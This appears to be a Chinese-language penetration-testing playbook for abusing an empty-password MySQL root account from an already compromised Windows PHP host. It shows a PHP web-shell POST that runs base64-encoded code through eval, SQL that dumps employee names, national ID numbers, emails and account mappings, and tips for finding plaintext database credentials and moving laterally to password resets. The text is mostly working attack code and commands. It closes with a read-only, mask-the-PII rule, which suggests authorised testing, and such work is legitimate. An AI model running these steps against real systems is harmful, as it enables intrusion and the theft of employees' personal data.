# 本机 MySQL root 空口令 → 业务库全量读取

## 0. 前置与判据
- 已在目标 Windows 应用主机取得任意命令执行（本例：Apache+PHP 站点经 SMB 写 mod_php 命令马，HTTP 由 mod_authn_ntlm 保护，任一有效域账号即可通过）。
- 主机存在 PHP CLI（判据：站点根同级有 `php/php.exe`，`php -m` 能看到 mysqli）。
- MySQL 监听 `127.0.0.1:3306`，`root` 只允许 localhost。**远程 3306 连不上不代表不存在空口令**——必须回到目标本机发起连接。
- 判定成立 = `real_connect` 返回 `ok=true errno=0` 且 `CURRENT_USER()=root@localhost`。

## 1. 用本机 PHP CLI 连库（最小验证）
先准备 PHP 源码，再 base64（避免命令行引号/编码问题）：

```php
mysqli_report(MYSQLI_REPORT_OFF);
$m = mysqli_init();
$ok = $m->real_connect("127.0.0.1","root","","autogestion",3306);
$out = ["ok" => (bool)$ok, "errno" => mysqli_connect_errno()];
if ($ok) {
    $r = $m->query("select version() v,current_user() cu,@@hostname h")->fetch_assoc();
    $out += $r;
}
echo json_encode($out);
```

把上面压缩成单行后 `base64_encode`，经既有命令马执行：

```
POST http://<APP_HOST>:<PORT>/<shell>.php
Authorization: NTLM (<DOMAIN>\<user>:<REDACTED>)
Content-Type: application/x-www-form-urlencoded

c="C:/<APACHE_DIR>/php/php.exe" -r "eval(base64_decode('<B64_PHP>'));"
```

> `c=` 参数名/封装方式取决于你的马（system/exec/cmd）。要点是**在目标主机本机**用 PHP CLI 调 mysqli，而不是从外部连 3306。

阳性回显：

```
[HOST] <hostname>
[OUT] ok=true errno=0 / v=5.7.17 cu=root@localhost h=<hostname>
```

## 2. 枚举面（只读）
```sql
SHOW DATABASES;
-- 典型：autogestion / interfaces / interfaces_pruebas / moodle / inventario / higrometro
--       + mysql / sys / performance_schema / information_schema

SHOW TABLES FROM autogestion;
SELECT COUNT(*) FROM users;               -- 员工主档
SELECT COUNT(*) FROM usuarios_sistemas;   -- 员工↔业务系统账号映射
SELECT COUNT(*) FROM sistemas;            -- 业务系统字典
SELECT COUNT(*) FROM password_resets;
```

## 3. 取敏感数据（示例，按需裁剪）
```sql
-- 业务系统字典
SELECT * FROM sistemas;

-- 员工 → 各系统账号名（这些账号名就是改密/解锁动作的驱动键）
SELECT us.user_id, s.nombre_sistema, us.cuenta_usuario_sistema
FROM usuarios_sistemas us LEFT JOIN sistemas s ON s.id = us.sistema_id
LIMIT 30;

-- 员工主档（姓名 / DNI / 企业邮箱 / 角色 / 状态）
SELECT id,name,dni,email,rol,estado,password FROM users LIMIT 20;
```

判据与影响面：
- `users` 行数 = 员工总人数（本例 174），字段含明文 DNI 与企业邮箱；
- `usuarios_sistemas` 行数 ≫ 员工数（本例 631 条、覆盖 20 个业务系统），给出每人每系统的账号名；
- `password` 字段可能为 NULL（口令不在本库），不必强求；
- 由此可直接进入“按员工+系统定位账号 → 驱动改密/解锁”的横向链。

## 4. 失败时常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `errno=1045` Access denied | root 有口令；回头找站点配置（globales.php / .env / web.config）里的明文库凭据 |
| `Call to undefined function mysqli_init` | PHP CLI 未编译 mysqli；改用 `mysql.exe` 或 PDO |
| 连接超时 | 端口不是 3306 / MySQL 只走命名管道；查 `my.ini` 与 `netstat -ano` |
| `-r` 报语法错 | 命令行引号/编码问题；坚持 base64+eval 或落临时 .php 文件执行 |
| 只能读部分库 | 该 root 非全权限；先 `SHOW GRANTS` 确认范围 |

## 5. 纪律
只读 `SELECT/SHOW`，不执行 `UPDATE/INSERT/DELETE/DDL`；导出的 PII（DNI/邮箱/账号映射）在报告与截图中必须脱敏。